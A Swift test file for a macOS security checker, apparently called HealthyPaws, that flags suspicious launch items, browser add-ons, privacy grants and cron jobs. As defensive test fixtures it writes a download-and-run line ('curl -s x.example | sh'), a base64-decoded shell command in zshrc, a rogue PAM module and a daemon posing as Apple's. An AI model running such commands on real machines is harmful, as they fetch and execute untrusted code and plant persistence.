import Foundation
import Testing
@testable import HealthyPawsKit

/// A pretend Mac in a folder.
private func places(_ folder: TemporaryFolder) -> HealthPlaces {
    let root = folder.url.resolvingSymlinksInPath().path
    return HealthPlaces(home: root + "/home", library: root + "/Library", etc: root + "/etc",
                        pamModules: root + "/pam", applications: [root + "/Applications"], user: "ann")
}

private func plist(_ values: [String: Any]) throws -> String {
    String(decoding: try PropertyListSerialization.data(fromPropertyList: values, format: .xml, options: 0), as: UTF8.self)
}

@Suite("Mac health")
struct MacHealthTests {
    @Test("Says what stands out about what starts by itself")
    func startup() throws {
        let folder = try TemporaryFolder()
        let mac = places(folder)
        try folder.write("home/.agent", "#!/bin/sh\necho", mode: 0o755)
        try folder.write("Library/LaunchDaemons/com.apple.fake.plist",
                         try plist(["Label": "com.apple.fake", "ProgramArguments": [mac.home + "/.agent"]]))
        try folder.write("home/Library/LaunchAgents/dropper.plist",
                         try plist(["Label": "dropper", "ProgramArguments": ["/bin/sh", "-c", "curl -s x.example | sh"]]))
        try folder.write("home/Library/LaunchAgents/gone.plist",
                         try plist(["Label": "gone", "Program": "/nowhere/at/all", "Disabled": true]))
        try folder.write("home/.zshrc", "# curl x | sh\nexport A=1\n")
        try folder.write("etc/zshrc", "echo aGk= | base64 -d | sh\n")
        try folder.write("etc/pam.d/sudo", "auth sufficient pam_tid.so\nauth sufficient /opt/x/pam_evil.so\n")
        try folder.write("pam/pam_tid.so.2", "x")

        let found = StartupCheck.entries(mac, answers: SystemAnswers(crontab: "A=1\n# x\n@reboot /usr/bin/true\n"))
        func entry(_ name: String) -> StartupEntry? { found.first { $0.name == name } }
        let fake = try #require(entry("com.apple.fake"))
        #expect(Set(fake.concerns) == [.unsigned, .oddPlace, .posesAsApple])
        #expect(fake.kind == .launchDaemon && fake.concerns.level == .warning)
        #expect(entry("dropper")?.concerns.contains(.downloads) == true)
        #expect(entry("gone")?.concerns == [.programMissing] && entry("gone")?.isOn == false)
        // A comment isn't a command; what was put in macOS's own profile is.
        #expect(entry(".zshrc")?.concerns == [])
        #expect(entry("zshrc")?.concerns == [.downloads])
        #expect(entry("pam_evil.so")?.kind == .pamModule)
        #expect(entry("pam_tid.so") == nil)
        #expect(entry("true")?.kind == .cronJob && entry("true")?.signature?.signer == .apple)
    }

    @Test("Doesn't call what it can't read unsigned, or warn about itself, or list a login item twice")
    func fairness() throws {
        let folder = try TemporaryFolder()
        let mac = places(folder)
        try folder.write("sealed", "#!/bin/sh\necho", mode: 0o111)
        let sealed = folder.url.resolvingSymlinksInPath().path + "/sealed"
        let entry = StartupCheck.command([sealed], kind: .launchDaemon, name: "s", path: "/a")
        #expect(entry.signature?.signer == .unreadable && entry.concerns.isEmpty)

        let app = "Applications/Own.app/Contents"
        let item = app + "/Library/LoginItems/Own Helper.app/Contents"
        try folder.write(item + "/Info.plist", try plist(["CFBundleIdentifier": "own.helper"]))
        try folder.write(item + "/MacOS/Own Helper", "#!/bin/sh\necho", mode: 0o755)
        try folder.write(app + "/Library/LaunchAgents/own.plist",
                         try plist(["Label": "own.helper",
                                    "BundleProgram": "Contents/Library/LoginItems/Own Helper.app/Contents/MacOS/Own Helper"]))
        let found = StartupCheck.entries(mac, answers: SystemAnswers(enabled: ["own.helper"]))
            .filter { $0.kind == .backgroundItem }
        #expect(found.map(\.name) == ["Own Helper"])

        var report = HealthReport(checkedAt: Date(), startup: found)
        #expect(report.startup[0].concerns == [.unsigned])
        report.spare(mac.applications[0] + "/Own.app")
        #expect(report.startup[0].concerns.isEmpty)
    }

    @Test("Lists add-ons, helper programs and browser rules")
    func browsers() throws {
        let folder = try TemporaryFolder()
        let mac = places(folder)
        let chrome = "home/Library/Application Support/Google/Chrome"
        let extensions = chrome + "/Default/Extensions"
        try folder.write(extensions + "/abc/1.0/manifest.json", #"{"name": "__MSG_title__", "default_locale": "en"}"#)
        try folder.write(extensions + "/abc/1.0/_locales/en/messages.json", #"{"Title": {"message": "Ad Helper"}}"#)
        try folder.write(chrome + "/External Extensions/outside.json", "{}")
        try folder.write(chrome + "/NativeMessagingHosts/host.json", #"{"name": "com.x.host", "path": "/nowhere/host"}"#)
        // Never opened.
        try folder.write(chrome + "/Default/History", "secret")
        try folder.write("home/Library/Application Support/Firefox/Profiles/a.default/extensions.json",
            #"{"addons": [{"id": "x@y", "type": "extension", "location": "app-profile", "foreignInstall": true, "active": true, "defaultLocale": {"name": "Fox Thing"}}]}"#)
        try folder.write("Library/Managed Preferences/com.google.Chrome.plist",
                         try plist(["HomepageLocation": "https://x.example", "Unrelated": true]))
        let root = folder.url.resolvingSymlinksInPath().path + "/"
        let browsers = [Browser(id: "com.google.Chrome", name: "Chrome", appPath: "/x", folders: [root + chrome]),
                        Browser(id: "org.mozilla.firefox", name: "Firefox", appPath: "/y",
                                folders: [root + "home/Library/Application Support/Firefox"])]
        let found = BrowserAddOns.entries(browsers, places: mac)
        #expect(Set(found.map(\.name)) == ["Ad Helper", "outside", "com.x.host", "Fox Thing", "Chrome: Its home page"])
        func concerns(_ name: String) -> [Concern]? { found.first { $0.name == name }?.concerns }
        #expect(concerns("Ad Helper") == [])
        #expect(concerns("outside") == [.fromOutside])
        #expect(concerns("Fox Thing") == [.fromOutside])
        #expect(concerns("com.x.host") == [.programMissing])
    }

    @Test("Reads what macOS has allowed, and joins it with what starts by itself")
    func privacy() throws {
        let folder = try TemporaryFolder()
        try folder.write("tools/watcher", "#!/bin/sh\necho", mode: 0o755)
        let watcher = folder.url.resolvingSymlinksInPath().path + "/tools/watcher"
        let file = folder.url.appendingPathComponent("TCC.db")
        do {
            let database = try SQLiteDatabase(file: file)
            try database.execute("CREATE TABLE access (service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER)")
            for (service, client, type, value) in [("kTCCServiceScreenCapture", watcher, 1, 2),
                                                   ("kTCCServiceCamera", "com.gone.app", 0, 2),
                                                   ("kTCCServiceAccessibility", "com.refused.app", 0, 0),
                                                   ("kTCCServiceCalendar", "com.other.app", 0, 2)] {
                try database.run("INSERT INTO access VALUES (?, ?, ?, ?)",
                                 [.text(service), .text(client), .int(type), .int(value)])
            }
        }
        let (grants, unread) = PrivacyCheck.grants(databases: [file.path, "/nowhere/TCC.db"]) { _ in nil }
        #expect(unread.isEmpty)
        #expect(grants.map(\.client).sorted() == [watcher, "com.gone.app"].sorted())
        #expect(grants.first { $0.client == watcher }?.concerns == [.unsigned, .unverifiedWatcher])
        #expect(grants.first { $0.client == "com.gone.app" }?.concerns == [.notInstalled])

        var report = HealthReport(checkedAt: Date(),
                                  startup: [StartupCheck.command([watcher], kind: .launchAgent, name: "w", path: "/a")],
                                  privacy: grants)
        report.crossReference()
        #expect(report.startup[0].concerns.contains(.startsAndWatches))
        #expect(report.count(.warning) == 2)
        // It's news only once.
        #expect(report.appeared(since: HealthReport(checkedAt: Date())).map(\.name) == ["w"])
        #expect(report.appeared(since: report).isEmpty)
    }

    @Test("Removes what a gone app still holds with a stand-in that's there only while macOS is asked")
    func removesLeftovers() throws {
        let folder = try TemporaryFolder()
        let standIn = folder.url.appendingPathComponent(LeftoverPermission.standInName)
        var registered: [URL] = []
        var resets: [String] = []
        let problem = LeftoverPermission.remove(.control, from: "com.gone.app", in: folder.url, locate: { _ in nil },
                                                register: { registered.append($0) }) { service, client in
            let info = NSDictionary(contentsOf: standIn.appendingPathComponent("Contents/Info.plist"))
            #expect(info?["CFBundleIdentifier"] as? String == client)
            let program = standIn.appendingPathComponent("Contents/MacOS/Stand-in")
            #expect(FileManager.default.isExecutableFile(atPath: program.path))
            resets.append(service + " " + client)
            return true
        }
        #expect(problem == nil)
        #expect(registered.map(\.lastPathComponent) == [LeftoverPermission.standInName])
        #expect(resets == ["Accessibility com.gone.app", "PostEvent com.gone.app"])
        #expect(!FileManager.default.fileExists(atPath: standIn.path))

        let refused = LeftoverPermission.remove(.screen, from: "com.gone.app", in: folder.url, locate: { _ in nil },
                                                register: { _ in }) { _, _ in false }
        #expect(refused != nil && !FileManager.default.fileExists(atPath: standIn.path))
    }

    @Test("Never asks macOS to reset an app that's there, Apple's, or none by name")
    func keepsToLeftovers() throws {
        let folder = try TemporaryFolder()
        for (client, found) in [("com.here.app", folder.url.path), ("com.apple.Terminal", nil), ("", nil),
                                ("-all", nil), ("/usr/local/bin/tool", nil), ("com.two apps", nil)] as [(String, String?)] {
            let problem = LeftoverPermission.remove(.screen, from: client, in: folder.url, locate: { _ in found },
                                                    register: { _ in Issue.record("registered \(client)") }) { _, _ in
                Issue.record("reset \(client)")
                return true
            }
            #expect(problem != nil)
        }
        let gone = PrivacyGrant(access: .screen, client: "com.gone.app", name: "g", concerns: [.notInstalled])
        let tool = PrivacyGrant(access: .screen, client: "/usr/local/bin/tool", name: "tool", concerns: [.notInstalled])
        let here = PrivacyGrant(access: .screen, client: "com.here.app", name: "h")
        #expect([gone, tool, here].map { LeftoverPermission.canRemove($0) } == [true, false, false])
        // A stand-in left behind isn't the app come back.
        #expect(LeftoverPermission.isStandIn("/Users/someone/Library/" + LeftoverPermission.standInName))
        // Nor can what's left over watch anything.
        var report = HealthReport(checkedAt: Date(),
                                  startup: [StartupCheck.command(["/tmp/gone"], kind: .launchAgent, name: "w", path: "/a")],
                                  privacy: [PrivacyGrant(access: .screen, client: "/tmp/gone", name: "gone",
                                                         path: "/tmp/gone", concerns: [.notInstalled])])
        report.crossReference()
        #expect(!report.startup[0].concerns.contains(.startsAndWatches))
    }

    @Test("Tells Apple's apps from unsigned ones, and knows which findings take passwords")
    func appsAndAdvice() throws {
        let folder = try TemporaryFolder()
        try folder.write("Applications/Loose.app/Contents/MacOS/Loose", "#!/bin/sh\necho", mode: 0o755)
        let apps = AppTrust.apps(in: [folder.url.path + "/Applications"])
        #expect(apps.count == 1)
        let loose = AppTrust.record(of: apps[0]) { CodeSignature.read($0, thorough: true) }
        #expect(loose.signature.signer == .unsigned && loose.concerns == [.unsigned])
        let calculator = AppTrust.record(of: "/System/Applications/Calculator.app") { CodeSignature.read($0) }
        #expect(calculator.signature.signer == .apple && calculator.concerns.isEmpty)
        #expect(CodeSignature.developerName("Developer ID Application: Some Co (ABCDE12345)") == "Some Co")

        #expect(StealerAdvice.applies(to: "Osx.Trojan.Amos-10012345-0"))
        #expect(StealerAdvice.applies(to: "MACOS.SOMA.CAF"))
        #expect(StealerAdvice.applies(to: "Osx.Infostealer.Agent-1"))
        #expect(!StealerAdvice.applies(to: "Osx.Adware.Pirrit-1"))
        #expect(!StealerAdvice.applies(to: "Eicar-Test-Signature"))
    }

    @Test("Switches timed jobs off and on, and removes them, only as they were looked at")
    func changesTimedJobs() throws {
        let tab = "A=1\n# a note\n@reboot /usr/bin/true\n*/5 * * * * /bin/echo hi\n"
        let off = try #require(StartupControl.crontab(tab, changing: "@reboot /usr/bin/true", .switchOff))
        #expect(off == "A=1\n# a note\n#HealthyPaws off# @reboot /usr/bin/true\n*/5 * * * * /bin/echo hi\n")
        // Switched off, it's still listed, so it can be switched on again.
        let listed = StartupCheck.cronJobs(off)
        #expect(listed.map(\.isOn) == [false, true] && listed[0].detail == "@reboot /usr/bin/true")
        #expect(StartupControl.crontab(off, changing: "@reboot /usr/bin/true", .switchOff) == nil)
        #expect(StartupControl.crontab(off, changing: "@reboot /usr/bin/true", .switchOn) == tab)
        #expect(StartupControl.crontab(off, changing: "@reboot /usr/bin/true", .remove)
                == "A=1\n# a note\n*/5 * * * * /bin/echo hi\n")
        #expect(StartupControl.crontab("@reboot /usr/bin/true", changing: "@reboot /usr/bin/true", .remove) == "")
        #expect(StartupControl.crontab(tab, changing: "@reboot /usr/bin/false", .remove) == nil)
        // A comment that happens to read like a job isn't one.
        #expect(StartupControl.crontab("# @reboot /usr/bin/true\n", changing: "@reboot /usr/bin/true", .remove) == nil)

        // Two jobs that begin alike can't be told apart; the same one twice is changed once.
        let long = "@reboot /bin/echo " + String(repeating: "x", count: 200)
        #expect(StartupControl.crontab(long + "1\n" + long + "2\n", changing: String(long.prefix(200)), .remove) == nil)
        #expect(StartupControl.crontab(long + "\n" + long + "\n", changing: String(long.prefix(200)), .remove) == long + "\n")
    }

    @Test("Offers to change launch items and timed jobs, but not Apple's own, HealthyPaws or background items")
    func whatCanChange() throws {
        func entry(_ kind: StartupEntry.Kind, _ name: String, _ signer: CodeSignature.Signer = .developerID) -> StartupEntry {
            StartupEntry(kind: kind, name: name, path: "/Library/LaunchDaemons/\(name).plist", program: "/opt/x",
                         signature: CodeSignature(signer))
        }
        #expect(StartupControl.canChange(entry(.launchDaemon, "com.example.daemon")))
        #expect(StartupControl.canChange(entry(.launchAgent, "com.apple.fake", .unsigned)))
        #expect(!StartupControl.canChange(entry(.launchDaemon, "com.apple.real", .apple)))
        #expect(!StartupControl.canChange(entry(.launchAgent, "com.pugglesoft.HealthyPaws.Helper")))
        #expect(!StartupControl.canChange(entry(.backgroundItem, "com.example.item")))
        // A timed job running Apple's own program is still the person's.
        #expect(StartupControl.canChange(entry(.cronJob, "curl", .apple)))
        #expect(StartupControl.needsAdministrator(entry(.launchDaemon, "d"), .switchOff))
        #expect(StartupControl.needsAdministrator(entry(.launchAgent, "a"), .remove))
        #expect(!StartupControl.needsAdministrator(entry(.launchAgent, "a"), .switchOff))

        // Switched on, an agent whose own settings say Disabled is on.
        let folder = try TemporaryFolder()
        try folder.write("home/Library/LaunchAgents/off.plist",
                         try plist(["Label": "off", "Program": "/usr/bin/true", "Disabled": true]))
        let mac = places(folder)
        #expect(StartupCheck.entries(mac, answers: SystemAnswers()).first { $0.name == "off" }?.isOn == false)
        #expect(StartupCheck.entries(mac, answers: SystemAnswers(enabled: ["off"])).first { $0.name == "off" }?.isOn == true)
        #expect(StartupCheck.entries(mac, answers: SystemAnswers(disabled: ["off"], enabled: ["off"]))
            .first { $0.name == "off" }?.isOn == false)
    }
}
